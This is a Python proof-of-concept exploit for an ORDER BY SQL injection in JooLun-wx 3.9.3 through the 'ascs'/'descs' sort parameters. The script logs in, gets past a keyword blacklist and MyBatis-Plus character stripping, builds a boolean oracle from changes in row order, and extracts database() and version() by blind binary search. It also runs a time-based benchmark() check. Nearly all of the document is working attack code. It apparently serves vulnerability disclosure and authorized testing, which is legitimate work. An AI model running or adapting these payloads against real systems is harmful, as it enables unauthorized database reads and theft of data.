#!/usr/bin/env python3
"""
PoC: SQL injection in ORDER BY through the sort parameters "ascs" / "descs" in JooLun-wx 3.9.3

Vulnerable code:
  joolun-wx/joolun-admin/src/main/java/com/joolun/web/core/resolver/SqlFilterArgumentResolver.java
  The resolver reads the request parameters "ascs" / "descs", checks them against a black list
  of 12 keywords and hands them to MyBatis-Plus OrderItem.asc() / desc(). The pagination
  interceptor appends the value to the SQL statement as "ORDER BY <value> ASC|DESC" without a
  white list and without escaping, so every SQL expression that contains no black-listed keyword
  is executed by MySQL.

Entry points (every controller method that declares a MyBatis-Plus "Page" argument), e.g.:
  GET /goodsspu/page                 back-office user holding the permission "mall:goodsspu:index"
  GET /weixin/api/ma/goodsspu/page   any logged-in mini-program member (header "third-session")

Important constraint:
  MyBatis-Plus 3.5.18.1 removes ' " < > & * + = # - ; and white space from OrderItem.column
  (com.baomidou.mybatisplus.core.toolkit.StringUtils#replaceAllBlank, called by OrderItem.setColumn).
  Comparison operators are therefore not available in the injection. This PoC uses
  "x in(v)"               for equality,
  "least(x,n) in(x)"      for "x <= n" (binary search),
  "benchmark(n,sha1(1))"  for time-based exploitation.

The PoC only reads database() and version() through a blind channel. Run it against systems you
are authorized to test.

Usage:
  python3 poc.py --url http://127.0.0.1:7500 --username admin --password <password>
  python3 poc.py --url http://127.0.0.1:7500 --token <back-office JWT>
  python3 poc.py --url http://127.0.0.1:7500 --third-session <mini-program member session>

Requires Python 3.7+ (standard library only).
"""
import argparse
import base64
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

# One of the 12 keywords rejected by SqlFilterArgumentResolver
BLACKLISTED_KEYWORD = "select"
# The payload most readers would try first. It fails on this version because MyBatis-Plus strips ">".
NAIVE_PAYLOAD = "if(ascii(substr(database(),1,1))>100,id,name)"
# Column pairs tried as the two branches of the boolean oracle; the first pair that produces
# two different row orders is used.
COLUMN_PAIRS = [
    ("id", "name"),
    ("name", "id"),
    ("id", "create_time"),
    ("create_time", "id"),
    ("id", "spu_code"),
    ("id", "shelf"),
]
ADMIN_ENDPOINT = "/goodsspu/page"
MEMBER_ENDPOINT = "/weixin/api/ma/goodsspu/page"


def http(method, url, headers=None, body=None, timeout=60):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    for key, value in (headers or {}).items():
        req.add_header(key, value)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            raw = resp.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as exc:
        raw = exc.read().decode("utf-8", "ignore")
    try:
        return json.loads(raw)
    except ValueError:
        return {"code": None, "msg": raw[:200]}


def login(base_url, username, password):
    cap = http("GET", base_url + "/captchaImage")
    body = {"username": username, "password": password}
    if cap.get("captchaEnabled"):
        path = os.path.abspath("captcha.jpg")
        with open(path, "wb") as handle:
            handle.write(base64.b64decode(cap["img"]))
        print("[*] The target shows a captcha (a simple arithmetic expression).")
        print("    Image saved to %s - open it and enter the result of the expression." % path)
        body["uuid"] = cap["uuid"]
        body["code"] = input("    captcha = ").strip()
    resp = http("POST", base_url + "/login", body=body)
    if resp.get("code") != 200:
        sys.exit("[!] Login failed: %s" % resp.get("msg"))
    return resp["token"]


def row_ids(resp):
    data = resp.get("data") if isinstance(resp.get("data"), dict) else {}
    return [str(row.get("id")) for row in data.get("records", [])]


def main():
    parser = argparse.ArgumentParser(description="PoC for ORDER BY SQL injection in JooLun-wx 3.9.3")
    parser.add_argument("--url", default="http://127.0.0.1:7500", help="base URL of the target")
    parser.add_argument("--username", help="back-office user name")
    parser.add_argument("--password", help="back-office password")
    parser.add_argument("--token", help="existing back-office JWT (skips the login)")
    parser.add_argument("--third-session", dest="third_session",
                        help="mini-program member session; tests %s instead of the back-office endpoint" % MEMBER_ENDPOINT)
    parser.add_argument("--benchmark", type=int, default=3000000,
                        help="iterations for the time-based check (default 3,000,000)")
    parser.add_argument("--skip-time", dest="skip_time", action="store_true", help="skip the time-based check")
    args = parser.parse_args()

    base_url = args.url.rstrip("/")
    if args.third_session:
        endpoint, headers = MEMBER_ENDPOINT, {"third-session": args.third_session}
        print("[*] Target: %s%s (mini-program member endpoint)" % (base_url, endpoint))
    else:
        if not args.token and not (args.username and args.password):
            parser.error("provide --username/--password, --token or --third-session")
        token = args.token or login(base_url, args.username, args.password)
        endpoint, headers = ADMIN_ENDPOINT, {"Authorization": "Bearer " + token}
        print("[*] Target: %s%s (back-office endpoint)" % (base_url, endpoint))
    print()

    requests = [0]

    def sort(payload, timeout=120):
        """GET <endpoint>?current=1&size=10[&ascs=<payload>]; returns (response, seconds)."""
        params = {"current": 1, "size": 10}
        if payload:
            params["ascs"] = payload          # "ascs=" (empty) would produce an empty ORDER BY column
        query = urllib.parse.urlencode(params, quote_via=urllib.parse.quote)
        requests[0] += 1
        start = time.time()
        resp = http("GET", base_url + endpoint + "?" + query, headers=headers, timeout=timeout)
        return resp, time.time() - start

    confirmed = []

    # 1. Baseline -------------------------------------------------------------------------------
    resp, _ = sort("")
    baseline = row_ids(resp)
    if resp.get("code") != 200:
        sys.exit("[!] The endpoint did not return a page (code=%s, msg=%s)" % (resp.get("code"), resp.get("msg")))
    print("[1] Baseline request: %d record(s), id order: %s" % (len(baseline), ", ".join(baseline)))

    # 2. Black list -----------------------------------------------------------------------------
    resp, _ = sort(BLACKLISTED_KEYWORD)
    print("[2] ascs=%s -> code %s, no SQL error: the keyword is dropped by the black list of SqlFilterArgumentResolver"
          % (BLACKLISTED_KEYWORD, resp.get("code")))

    # 3. Naive payload (informational) ----------------------------------------------------------
    resp, _ = sort(NAIVE_PAYLOAD)
    msg = str(resp.get("msg", ""))
    if resp.get("code") == 200:
        print("[3] ascs=%s -> executed: this target does not filter the sort column" % NAIVE_PAYLOAD)
    elif "SQLSyntaxErrorException" in msg or "SQL syntax" in msg:
        near = re.search(r"near '([^']*)'", msg)
        print("[3] ascs=%s -> code %s, SQL syntax error" % (NAIVE_PAYLOAD, resp.get("code")))
        print("    The \">\" never reaches MySQL. MyBatis-Plus 3.5.18.1 removes ' \" < > & * + = # - ; and white space")
        print("    from the sort column, so MySQL receives \"ORDER BY if(ascii(substr(database(),1,1))100,id,name) ASC\".")
        if near:
            print("    Database error: ... near '%s'" % near.group(1))
    else:
        print("[3] ascs=%s -> code %s: %s" % (NAIVE_PAYLOAD, resp.get("code"), msg.strip()[:120]))

    # 4. Boolean oracle ---------------------------------------------------------------------------
    oracle_columns, true_order, false_order = None, None, None
    for first, second in COLUMN_PAIRS:
        resp_t, _ = sort("if(1,%s,%s)" % (first, second))
        resp_f, _ = sort("if(0,%s,%s)" % (first, second))
        order_t, order_f = row_ids(resp_t), row_ids(resp_f)
        if resp_t.get("code") == 200 and resp_f.get("code") == 200 and order_t and order_t != order_f:
            oracle_columns, true_order, false_order = (first, second), order_t, order_f
            break
    if oracle_columns:
        first, second = oracle_columns
        print("[4] Boolean oracle: ascs=if(1,%s,%s) -> %s" % (first, second, ", ".join(true_order)))
        print("                    ascs=if(0,%s,%s) -> %s" % (first, second, ", ".join(false_order)))
        print("    Two different row orders: MySQL evaluates the injected expression in ORDER BY.")
        confirmed.append("boolean oracle: two different row orders for a true and a false condition")
    else:
        print("[4] Boolean oracle: not available on this data (needs at least two records with different column values)")

    # 5. Blind extraction of database() and version() --------------------------------------------
    def oracle(expr):
        return row_ids(sort("if(%s,%s,%s)" % (expr, *oracle_columns))[0]) == true_order

    def extract(func):
        """Binary search on the ASCII code of every character; 1 + 7 requests per character."""
        value = ""
        for pos in range(1, 33):
            char = "ascii(substr(%s(),%d,1))" % (func, pos)
            if oracle("%s in(0)" % char):               # code 0 = end of the string
                break
            low, high = 1, 127                          # printable ASCII
            while low < high:
                mid = (low + high) // 2
                if oracle("least(%s,%d) in(%s)" % (char, mid, char)):   # true when code <= mid
                    high = mid
                else:
                    low = mid + 1
            value += chr(low)
        return value

    if oracle_columns:
        before = requests[0]
        database, version = extract("database"), extract("version")
        print("[5] Blind extraction, binary search on \"least(ascii(substr(<expr>,pos,1)),n) in(ascii(substr(<expr>,pos,1)))\":")
        print("    database() = %r" % database)
        print("    version()  = %r  (%d requests)" % (version, requests[0] - before))
        confirmed.append("blind extraction: database()=%r, version()=%r" % (database, version))

    # 6. Time-based ------------------------------------------------------------------------------
    if not args.skip_time:
        column = oracle_columns[0] if oracle_columns else "id"
        expression = "benchmark(%d,sha1(1))" % args.benchmark
        _, fast = sort("if(0,%s,%s)" % (expression, column))
        _, slow = sort("if(1,%s,%s)" % (expression, column))
        print("[6] Time-based check with ascs=if(<cond>,%s,%s): cond 0 -> %.2f s | cond 1 -> %.2f s"
              % (expression, column, fast, slow))
        if slow > 0.5 and slow > 5 * max(fast, 0.02):
            print("    The benchmark runs once per sorted row; \"sleep\" is black-listed, \"benchmark\" is not.")
            confirmed.append("time-based delay: %.2f s for a true condition vs %.2f s for a false one" % (slow, fast))

    # Result -------------------------------------------------------------------------------------
    print()
    if confirmed:
        print("[+] Result: VULNERABLE - %s%s" % (base_url, endpoint))
        for item in confirmed:
            print("    - %s" % item)
        print("    Total requests: %d" % requests[0])
        return 0
    print("[-] Result: NOT confirmed on %s%s" % (base_url, endpoint))
    return 1


if __name__ == "__main__":
    sys.exit(main())
